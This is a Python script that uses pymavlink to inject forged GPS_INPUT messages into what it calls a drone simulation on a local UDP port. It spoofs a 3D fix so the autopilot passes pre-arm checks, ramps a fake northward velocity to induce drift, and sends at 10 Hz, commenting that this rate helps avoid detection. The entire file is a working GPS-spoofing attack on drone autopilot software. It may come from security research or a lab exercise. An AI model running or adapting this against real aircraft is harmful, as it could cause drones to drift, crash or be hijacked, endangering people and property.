from pymavlink import mavutil
import time

connection = mavutil.mavlink_connection('udpin:localhost:14552') #in order to conect with the drone simulation
connection.wait_heartbeat()
print("Connected! Sending Manipulation ...")

fake_vx = 0.5

while True:
    if fake_vx < 1.5:
        fake_vx += 0.05

    connection.mav.gps_input_send(
        int(time.time() * 1e6), # time_usec
        0,                      # gps_id
        8,                      # ignore_flags
        0,                      # time_week_ms
        0,                      # time_week
        3,                      # fix_type: 3 (3D Fix) - In order to get "PreArm Good"!
        -353632621,             # lat: -35.3632621 * 1e7 -->coordinates for home
        1491652374,             # lon: 149.1652374 * 1e7 -->coordinates for home
        584,                    # alt
        0.5,                    # hdop
        0.5,                    # vdop
        fake_vx,                # vn --> simulating drift north
        0,                      # ve
        0,                      # vd
        0.1,                    # speed_accuracy
        0.1,                    # horiz_accuracy
        0.1,                    # vert_accuracy
        15,                     # satellites_visible
        0                       # yaw
    )
    time.sleep(0.1) # 10Hz to avoid being detected due to irregularities in timestamp